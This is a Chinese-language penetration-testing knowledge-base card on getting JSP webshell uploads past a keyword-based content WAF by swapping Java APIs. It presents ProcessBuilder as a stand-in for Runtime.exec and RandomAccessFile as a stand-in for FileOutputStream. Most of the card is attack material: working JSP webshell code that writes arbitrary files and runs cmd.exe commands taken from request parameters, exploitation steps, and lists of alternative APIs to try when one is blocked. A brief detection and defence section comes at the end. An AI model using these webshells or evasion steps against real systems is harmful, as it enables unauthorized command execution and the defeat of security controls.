---
id: web-generic-file-upload-content-waf-api-equivalence-replacement
title: 内容型 WAF 按敏感类/函数名拦截时用能力等价 API 替换：ProcessBuilder 顶替 Runtime.exec、RandomAccessFile 顶替 FileOutputStream，功能不变绕过 JSP 上传内容检测
type: scenario
domain: web
path: web/generic/file-upload
technique: content-waf-keyword-api-equivalence-replacement
tags:
- web
- file-upload
- waf-bypass
- jsp
- java
- webshell
- api-equivalence
- keyword-evasion
- processbuilder
- randomaccessfile
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1196
  verified_at: '2026-12-13T23:38:42+08:00'
  notes: 已对照原文全文与8张图片核对：FileOutputStream 版本被拦（Web Page Blocked 含 Attack ID）、RandomAccessFile 版本返回 200 成功、ProcessBuilder 顶替 Runtime.exec 亲测绕 YxlinkWAF 与原文一致；单案例记录，未独立复现
url: /docs/web/generic/file-upload/web-generic-file-upload-content-waf-api-equivalence-replacement/
draft: false
kb_aliases:
- ProcessBuilder 绕 WAF
- RandomAccessFile 绕 WAF
- 等价类替换绕过
- 敏感函数替换
- Runtime.exec 被拦换 ProcessBuilder
- FileOutputStream 被拦换 RandomAccessFile
- JSP 上传内容检测绕过
---

## 一句话结论

内容型 WAF/查杀按敏感类名与函数名（`Runtime.getRuntime().exec`、`FileOutputStream` 等）拦截 JSP 上传内容时，不必做编码或混淆——换用 Java 中能力等价但不在规则库里的 API 即可：命令执行改用 `new ProcessBuilder(...).start()`，文件写入改用 `RandomAccessFile` 的 `seek`+`write`，功能完全不变，WAF 因看不到被拦关键字而放行（原文实测 FileOutputStream 版本被拦，RandomAccessFile 版本上传成功）。

## 原理

- **检测面是字面关键字**：内容型 WAF 与 webshell 查杀引擎大多对请求体/落盘文件做字符串或正则匹配，规则围绕历史 webshell 的高频类与方法名（`Runtime.getRuntime`、`exec(`、`FileOutputStream`、`eval`、`ProcessBuilder` 之外的旧写法等）建立。规则命中即拦截，与代码真实行为无关。
- **同一能力有多个 API**：Java 标准库为同一功能提供多条路径——
  - 命令执行：`Runtime.getRuntime().exec(...)` 与 `ProcessBuilder("cmd.exe","/c",...).start()`（后者还能直接传参数数组，语义更完整）；
  - 文件写入：`FileOutputStream(...).write(...)`、`FileWriter`、`Files.write`、`FileChannel`，以及 `RandomAccessFile(path,"rw")` 后 `seek(length)`+`write(bytes)`。
  这些类都是公开、明文、无混淆的普通 API；换掉被拦的那一个，代码功能等价，而针对旧关键字的规则不再命中。
- **为什么成立**：WAF 规则库的覆盖面永远滞后于语言 API 的广度；攻击者通过“不断删改定位被拦内容，再查阅文档找可替代的函数或类”找到未收录的等价实现。原文对 `Runtime.exec`→`ProcessBuilder` 路线注明亲测可绕过 YxlinkWAF；写文件演示中，`FileOutputStream` 版本的 JSP 上传被 WAF 拦截（返回拦截页、含 Attack ID），仅把写文件类换成 `RandomAccessFile` 后请求返回 200 并落盘成功。
- **与反射/编码绕过的区别**：反射+字符串编码是把旧类名藏起来；本手法不隐藏任何东西，只是改用另一条合法 API 路径，因此对“只看类名关键字”的规则同样有效，且代码更短、更稳定。它不能绕过按行为（RASP、进程创建监控）或语义（AST）分析的检测。
- **代价**：需要花时间定位被拦关键字并寻找等价 API；对同一功能可能有多个候选（文件写入可依次尝试 `RandomAccessFile`、`FileWriter`、`Files.write`）。

## 触发条件

- 上传点会把文件落到 Web 可解析目录（JSP 可执行），但请求体/文件内容经过内容型 WAF 或 webshell 查杀检测。
- 检测基于类名/函数名关键字，而非行为或语法树分析。
- 目标为 Java/JSP 环境，标准库可用（无需额外依赖）。
- 仅对授权目标测试。

## 利用步骤

1. 用一段只含被拦 API 的最小 JSP（如 `new FileOutputStream(...).write(...)` 或 `Runtime.getRuntime().exec(...)`）上传，确认被内容检测拦截（响应为 WAF 拦截页/Attack ID）。
2. 按功能找等价 API：命令执行换 `ProcessBuilder`；文件写入换 `RandomAccessFile`（或 `FileWriter`、`Files.write`）。
3. 保持 JSP 结构不变，只替换类/方法，重新上传；对比响应（原文中 RandomAccessFile 版本返回 200，而 FileOutputStream 版本被拦）。
4. 若仍被拦，继续换下一个等价实现，或用分片/编码等其它层绕过；成功后访问落盘文件验证功能。
5. 记录被拦与放行的最小差异，作为规则覆盖缺口证据。

## PoC

```jsp
<%-- 被拦版本：FileOutputStream 命中内容规则 --%>
<%@ page import="java.io.*" %>
<% new java.io.FileOutputStream(application.getRealPath("/")+"/"+request.getParameter("f"))
       .write(request.getParameter("c").getBytes()); %>

<%-- 放行版本：仅换成 RandomAccessFile，功能等价 --%>
<%@ page import="java.io.*" %>
<%
RandomAccessFile randomFile = new RandomAccessFile(application.getRealPath("/")+"/"+request.getParameter("f"),"rw");
long fileLength = randomFile.length();
randomFile.seek(fileLength);
randomFile.write(request.getParameter("c").getBytes());
%>
```

```jsp
<%-- 命令执行等价替换 --%>
<% new ProcessBuilder("cmd.exe","/c",request.getParameter("cmd")).start(); %>
<%-- 对照：new Runtime.getRuntime().exec(request.getParameter("cmd")) 常被规则命中 --%>
```

```text
原文演示：
FileOutputStream 版本  -> Web Page Blocked!（响应含 Attack ID）
RandomAccessFile 版本 -> HTTP 200，脚本落盘可执行
（ProcessBuilder 路线原文注明亲测可绕过 YxlinkWAF）
```

## 变体与关联

- **文件写入等价链**：`RandomAccessFile` → `FileWriter` → `Files.write` → `FileChannel.write`，按 WAF 覆盖情况逐个尝试。
- **命令执行等价链**：`ProcessBuilder` → `Runtime.exec`（若规则漏掉）→ 反射/脚本引擎调用（见 [[web-java-rce-jsp-webshell-reflection-string-obfuscation-evasion]]，那条路线用反射+字符串编码隐藏类名，与本卡的“明文换 API”互补）。
- **其它内容层绕过**：短标签、注释打断关键字、`php://input`、双层 base64 等见 [[web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput]]；分阶段写马见 [[web-generic-file-upload-writer-stager-intruder-request-splitting]]。
- **边界**：检测若升级为行为/语义分析（RASP、AST、进程监控），单纯换 API 无效；上传目录禁止脚本解析时需配合解析/后缀类漏洞。

## 检测与防御

- **检测侧**：内容规则不要只枚举类名/函数名，应结合 AST/字节码语义识别“命令执行/文件写入”能力组合（如“外部可控参数 + 进程创建/文件写”）；对上传的 JSP 做编译期与运行期双重检测。
- **防御侧**：上传目录禁止脚本解析（这是根本）；上传内容做真实类型校验与重命名；部署 RASP/行为监控，检测 Web 进程创建子进程与异常写文件；JSP 上传仅限白名单后缀且落盘不可执行。
- **运营**：关注 WAF 放行日志中出现 `ProcessBuilder`、`RandomAccessFile`、`FileWriter` 等“合法但不常见于上传内容”的类名组合。
